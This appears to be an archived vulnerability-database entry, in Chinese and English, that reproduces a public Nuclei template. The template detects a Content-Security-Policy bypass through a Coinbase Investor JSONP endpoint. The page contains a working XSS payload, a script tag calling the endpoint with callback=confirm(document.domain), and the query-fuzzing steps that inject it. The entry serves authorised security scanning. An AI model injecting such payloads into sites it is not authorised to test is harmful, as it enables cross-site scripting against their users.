---
title: 'coinbase-investor-csp-bypass: Content-Security-Policy Bypass - Coinbase Investor'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Coinbase Investor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/coinbase-investor-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/vD4mKWbFQzPBkg7T_GKMto59O_v61xN5f1lra0mEwUwyrAKp_KiS4bgoMHicw0vACgGHJud29FzONLj0v5h0hH6XzY8gC9VqFbVuwafRPY1UtB4waoPxtBQpyA
references:
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-coinbase-commerce_26653
- https://investor.coinbase.com/
- https://www.coinbase.com/blog/coinbases-philosophy-on-account-removal-and-content-moderation
- https://help.coinbase.com/en/coinbase/privacy-and-security
---

# coinbase-investor-csp-bypass: Content-Security-Policy Bypass - Coinbase Investor

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vD4mKWbFQzPBkg7T_GKMto59O_v61xN5f1lra0mEwUwyrAKp_KiS4bgoMHicw0vACgGHJud29FzONLj0v5h0hH6XzY8gC9VqFbVuwafRPY1UtB4waoPxtBQpyA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Coinbase Investor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: coinbase-investor-csp-bypass

info:
  name: Content-Security-Policy Bypass - Coinbase Investor
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,coinbase-investor,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "coinbase.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: coinbase_investor_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://investor.coinbase.com/feed/People.svc/GetPeopleList?callback=confirm(document.domain);"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "coinbase_investor_csp_xss == true"
# digest: 4a0a00473045022100bb5a485b295a846fa6bae8522506b4ffd3483d42da6d382ebe0c590730c8a0bc02203a041bf2e7bc445d019ac36875e7faf6243d2524914b927437549330a3e6e18c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_coinbase-investor-csp-bypass-content-security-policy-bypass-coinbase-investor.yaml`](../../pocs/2025/2025_coinbase-investor-csp-bypass-content-security-policy-bypass-coinbase-investor.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/coinbase-investor-csp-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-coinbase-commerce_26653
- https://investor.coinbase.com/
- https://www.coinbase.com/blog/coinbases-philosophy-on-account-removal-and-content-moderation
- https://help.coinbase.com/en/coinbase/privacy-and-security
